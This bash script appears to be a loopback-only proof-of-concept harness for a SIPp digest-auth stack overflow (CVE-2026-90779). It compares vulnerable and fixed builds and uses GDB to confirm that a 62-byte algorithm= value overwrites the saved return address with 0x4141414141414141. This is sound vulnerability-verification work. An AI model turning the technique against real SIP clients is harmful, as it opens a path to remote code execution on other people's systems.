#!/usr/bin/env bash
# Loopback wire path for CVE-2026-90779: a real SIPp UAC answers a real 401
# challenge whose algorithm= value is 62 chosen bytes. Everything binds to
# 127.0.0.1 only; every UAS is killed on exit.
set -uo pipefail
ROOT=$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")/.." && pwd)
cd "$ROOT"
OUT=${1:-"$ROOT/wire/replay"}
mkdir -p "$OUT"

run_uas() {
    local bin=$1 scene=$2 port=$3 tag=$4 trace=${5:-}
    local args=(-sf "wire/$scene" -i 127.0.0.1 -p "$port" -nostdin -m 1 -l 1 -timeout 25s)
    if [[ -n $trace ]]; then args+=(-trace_msg -message_file "$OUT/$trace"); fi
    ASAN_OPTIONS=detect_leaks=0 "$bin" "${args[@]}" > "$OUT/$tag.log" 2>&1 &
    UAS_PID=$!
}

run_uac() {
    local bin=$1 port=$2 tag=$3 trace=${4:-}
    local args=(-sf wire/uac-auth.xml 127.0.0.1:"$port" -i 127.0.0.1 -p "$((port + 1))"
        -nostdin -au sippuser -ap sippassword -m 1 -l 1 -timeout 15s)
    if [[ -n $trace ]]; then args+=(-trace_msg -message_file "$OUT/$trace"); fi
    ASAN_OPTIONS=detect_leaks=0 timeout 30s "$bin" "${args[@]}" > "$OUT/$tag.log" 2>&1
    printf '%d' "$?" > "$OUT/$tag.rc"
}

cleanup() {
    if [[ -n ${UAS_PID:-} ]]; then
        kill "$UAS_PID" 2>/dev/null || true
        wait "$UAS_PID" 2>/dev/null || true
    fi
}
trap cleanup EXIT
UAS_PID=

# Arm 1: vulnerable ASan UAC, 62-byte algorithm= challenge.
run_uas ./out-vuln/sipp uas-401-attack.xml 15061 w1-uas
sleep 2
run_uac ./out-vuln/sipp 15061 w1-uac-vuln-attack
cleanup; UAS_PID=

# Arm 2: fixed v3.7.8 ASan UAC, same challenge.
run_uas ./out-fixed/sipp uas-401-attack.xml 15071 w2-uas
sleep 2
run_uac ./out-fixed/sipp 15071 w2-uac-fixed-attack
cleanup; UAS_PID=

# Arm 3: vulnerable ASan UAC, safe algorithm=MD5 challenge.
run_uas ./out-vuln/sipp uas-401-safe.xml 15081 w3-uas
sleep 2
run_uac ./out-vuln/sipp 15081 w3-uac-vuln-safe
cleanup; UAS_PID=

# Arm 4: vulnerable plain UAC under read-only GDB; saved return target and
# its mappings are inspected at auth.cpp:190, then execution continues.
run_uas ./out-vuln/sipp uas-401-attack.xml 15091 w4-uas w4-uas-messages.log
sleep 2
gdb -q -batch -ex 'set pagination off' \
    -ex "break $ROOT/build-vuln/sipp-3.7.7/src/auth.cpp:190" \
    -ex run -ex 'printf "\n=== FRAME ===\n"' -ex 'bt 4' \
    -ex 'printf "\n=== STACK AT RSP ===\n"' -ex 'x/12gx $rsp' \
    -ex 'printf "\n=== RIP TARGET MAPPING ===\n"' -ex 'info proc mappings' \
    -ex 'printf "\n=== CONTINUE ===\n"' -ex continue -ex 'bt 3' \
    -ex 'info registers rip' \
    --args ./out-vuln-plain/sipp -sf wire/uac-auth.xml 127.0.0.1:15091 \
    -i 127.0.0.1 -p 15092 -nostdin -au sippuser -ap sippassword \
    -m 1 -l 1 -timeout 15s -trace_msg \
    -message_file "$OUT/w4-uac-messages.log" > "$OUT/w4-uac-gdb.log" 2>&1
printf '%d' "$?" > "$OUT/w4-uac-gdb.rc"
cleanup; UAS_PID=

pass=0; fail=0
check() {
    if eval "$2"; then printf 'PASS %s\n' "$1"; pass=$((pass + 1))
    else printf 'FAIL %s\n' "$1"; fail=$((fail + 1)); fi
}
f() { cat "$OUT/$1" 2>/dev/null; }
check 'w1-wire-asan-write62' \
    "f w1-uac-vuln-attack.log | grep -q 'WRITE of size 62' && f w1-uac-vuln-attack.log | grep -q 'auth.cpp:189' && f w1-uac-vuln-attack.log | grep -q 'call.cpp:4058'"
check 'w2-fixed-no-asan' \
    "! f w2-uac-fixed-attack.log | grep -q AddressSanitizer && f w2-uac-fixed-attack.log | grep -q 'must use MD5'"
check 'w3-safe-no-asan' \
    "! f w3-uac-vuln-safe.log | grep -q AddressSanitizer"
check 'w4-wire-saved-rip-and-sigsegv' \
    "f w4-uac-gdb.log | grep -q 'auth.cpp:190' && f w4-uac-gdb.log | grep -q '0x4141414141414141' && f w4-uac-gdb.log | grep -q 'SIGSEGV, Segmentation fault'"
check 'w4-target-not-mapped' \
    "! f w4-uac-gdb.log | grep -A200 'RIP TARGET MAPPING' | grep -q '0x4141414141414141'"
printf 'TOTAL: %d PASS / %d FAIL\n' "$pass" "$fail"
[[ $fail -eq 0 ]]
